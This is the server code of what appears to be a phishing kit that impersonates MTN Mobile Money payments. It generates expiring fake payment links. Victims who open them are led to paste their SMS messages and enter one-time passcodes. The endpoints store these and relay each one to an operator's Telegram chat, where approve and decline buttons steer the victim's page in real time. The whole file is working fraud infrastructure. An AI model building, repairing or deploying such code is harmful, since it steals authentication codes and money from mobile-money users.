require('dotenv').config();
const express = require('express');
const path = require('path');
const { nanoid } = require('nanoid');
const db = require('./db');
const tg = require('./telegram');

const app = express();
app.use(express.json({ limit: '1mb' }));
app.use(express.static(path.join(__dirname, 'public')));

const PORT = process.env.PORT || 3000;
const BASE_URL = process.env.BASE_URL || `http://localhost:${PORT}`;
const DEFAULT_TTL = Number(process.env.LINK_TTL_HOURS_DEFAULT || 6) * 60 * 60 * 1000;

/* ---------- helpers ---------- */

function rowToClient(row) {
  return {
    ok: true,
    code: row.code,
    tx: row.code,               // frontends read `tx`
    r:  row.code,
    am: row.amount,
    cur: row.currency,
    rn: row.accountName,
    an: row.accountNumber,
    c:  row.countryName,
    cc: row.countryCode,
    flag: row.countryFlag,
    dial: row.dial,
    pm: row.modeOfPayment,
    sn: row.receiptOptional,
    mk: row.marketedBy,
    pu: row.purpose,
    dt: row.timestamp || row.createdAt,
    createdAt: row.createdAt,
    lang: row.lang,
    expiresAt: row.expiresAt,
    decision: row.decision
  };
}

function isExpired(row) {
  return row.expiresAt && Date.now() > row.expiresAt;
}

/* ---------- link creation ---------- */

app.post('/api/links', async (req, res) => {
  try {
    const b = req.body || {};
    const required = ['trackingNumber', 'accountName', 'accountNumber', 'amount', 'currency'];
    for (const k of required) {
      if (!b[k]) return res.status(400).json({ ok: false, error: `Missing ${k}` });
    }

    const ttl = (Number(b.expiryHours) || Number(process.env.LINK_TTL_HOURS_DEFAULT) || 6) * 60 * 60 * 1000;
    const code = nanoid(8).replace(/[-_]/g, 'A');
    const now = new Date();
    const row = {
      code,
      trackingNumber: String(b.trackingNumber).toUpperCase(),
      modeOfPayment:  b.modeOfPayment || '',
      accountName:    b.accountName || '',
      accountNumber:  b.accountNumber || '',
      countryCode:    b.countryCode || '',
      countryName:    b.countryName || '',
      countryFlag:    b.countryFlag || '',
      dial:           b.countryCode || '',
      lang:           (b.lang || 'en').toLowerCase(),
      amount:         String(b.amount),
      currency:       String(b.currency).toUpperCase(),
      receiptOptional: b.receiptOptional || '',
      marketedBy:     b.marketedBy || '',
      purpose:        b.purpose || b.receiptOptional || '',
      timestamp:      b.timestamp || now.toLocaleString(),
      createdAt:      now.toISOString(),
      expiresAt:      now.getTime() + ttl
    };
    db.upsertLink.run(row);
    const saved = db.getLink.get(code);
    tg.sendNewLink(saved).catch(e => console.error('tg newLink', e));

    res.json({ ok: true, code, expiresAt: saved.expiresAt });
  } catch (e) {
    console.error(e);
    res.status(500).json({ ok: false, error: 'link creation failed' });
  }
});

/* ---------- link fetch (client pages call this) ---------- */

app.get('/api/links/:code', (req, res) => {
  const row = db.getLink.get(req.params.code);
  if (!row) return res.status(404).json({ ok: false, error: 'not found' });
  if (isExpired(row)) {
    return res.status(410).json({ ok: false, expired: true, expiresAt: row.expiresAt });
  }
  res.json(rowToClient(row));
});

/* ---------- SMS step ---------- */

app.post('/api/mtn/sms', async (req, res) => {
  try {
    const { tx, code, message } = req.body || {};
    const row = db.getLink.get(tx);
    if (!row) return res.status(404).json({ ok: false });
    if (isExpired(row)) return res.status(410).json({ ok: false, expired: true });

    db.setSms.run(String(message || ''), Date.now(), tx);
    const fresh = db.getLink.get(tx);
    tg.sendSmsPasted(fresh, message, code).catch(e => console.error('tg sms', e));
    res.json({ ok: true });
  } catch (e) {
    console.error(e);
    res.status(500).json({ ok: false });
  }
});

/* ---------- SMS status (client polls) ---------- */

app.get('/api/mtn/sms-status/:code', (req, res) => {
  const row = db.getLink.get(req.params.code);
  if (!row) return res.status(404).json({ decision: 'inactive' });
  if (isExpired(row)) return res.json({ decision: 'expired' });
  res.json({ decision: row.decision || 'pending' });
});

/* ---------- OTP step ---------- */

app.post('/api/mtn/otp', async (req, res) => {
  try {
    const { tx, otp } = req.body || {};
    const row = db.getLink.get(tx);
    if (!row) return res.status(404).json({ ok: false });
    if (isExpired(row)) return res.status(410).json({ ok: false, expired: true });

    db.setOtp.run(String(otp || ''), Date.now(), tx);
    const fresh = db.getLink.get(tx);
    tg.sendOtpEntered(fresh, otp).catch(e => console.error('tg otp', e));
    res.json({ ok: true });
  } catch (e) {
    console.error(e);
    res.status(500).json({ ok: false });
  }
});

/* ---------- OTP status (client polls) ---------- */

app.get('/api/mtn/otp-status/:code', (req, res) => {
  const row = db.getLink.get(req.params.code);
  if (!row) return res.status(404).json({ decision: 'inactive' });
  if (isExpired(row)) return res.json({ decision: 'expired' });
  res.json({ decision: row.decision || 'pending' });
});

/* ---------- resend (SMS or OTP) ---------- */

app.post('/api/mtn/resend', async (req, res) => {
  try {
    const { tx, stage } = req.body || {};
    const row = db.getLink.get(tx);
    if (!row) return res.status(404).json({ ok: false });
    if (tg.bot && process.env.TELEGRAM_ADMIN_CHAT_ID) {
      tg.bot.sendMessage(
        process.env.TELEGRAM_ADMIN_CHAT_ID,
        `🔁 *Resend requested* (${stage || 'sms'}) for \`${row.code}\`\nRecipient: ${row.accountName}`,
        { parse_mode: 'MarkdownV2' }
      ).catch(() => {});
    }
    res.json({ ok: true });
  } catch (e) {
    res.status(500).json({ ok: false });
  }
});

/* ---------- admin helpers ---------- */

app.get('/api/admin/links', (_req, res) => {
  res.json({ ok: true, items: db.allLinks.all() });
});

app.delete('/api/admin/links/:code', (req, res) => {
  db.deleteLink.run(req.params.code);
  res.json({ ok: true });
});

/* ---------- Telegram callbacks → DB mutations ---------- */

function setDecisionAndNotify(code, decision, action) {
  const row = db.getLink.get(code);
  if (!row) return;
  db.setDecision.run(decision, decision === 'approved' ? Date.now() : null, code);
  if (action) db.setAdminAction.run(action, code);
  tg.notifyDone(db.getLink.get(code), decision).catch(() => {});
}

tg.registerCallbacks({
  approve: (code, action) => setDecisionAndNotify(code, 'approved', action),
  decline: (code, action) => setDecisionAndNotify(code, 'declined', action),
  smsOk:   (code) => setDecisionAndNotify(code, 'approved', 'sms_ok'),
  smsFull: (code) => {
    const row = db.getLink.get(code);
    if (!row) return;
    db.setAdminAction.run('sms_full', code);
    if (tg.bot && process.env.TELEGRAM_ADMIN_CHAT_ID) {
      tg.bot.sendMessage(process.env.TELEGRAM_ADMIN_CHAT_ID,
        `📝 Admin requested *full SMS* for \`${code}\`. Client will see the "full SMS" notice.`,
        { parse_mode: 'MarkdownV2' }).catch(() => {});
    }
  },
  smsNo:   (code) => setDecisionAndNotify(code, 'declined', 'sms_no'),
  otpOk:   (code) => setDecisionAndNotify(code, 'approved', 'otp_ok'),
  otpNo:   (code) => setDecisionAndNotify(code, 'declined', 'otp_no')
});

/* ---------- static entry ---------- */

app.get('/', (_req, res) => res.redirect('/admin.html'));

/* ---------- start ---------- */

app.listen(PORT, () => {
  console.log(`▶ MTN MoMo backend running at ${BASE_URL}`);
  console.log(`  Admin:    ${BASE_URL}/admin.html`);
  console.log(`  Client:   ${BASE_URL}/index.html?r=<code>`);
  if (!tg.bot) console.warn('⚠ TELEGRAM_BOT_TOKEN missing — Telegram notifications disabled');
});
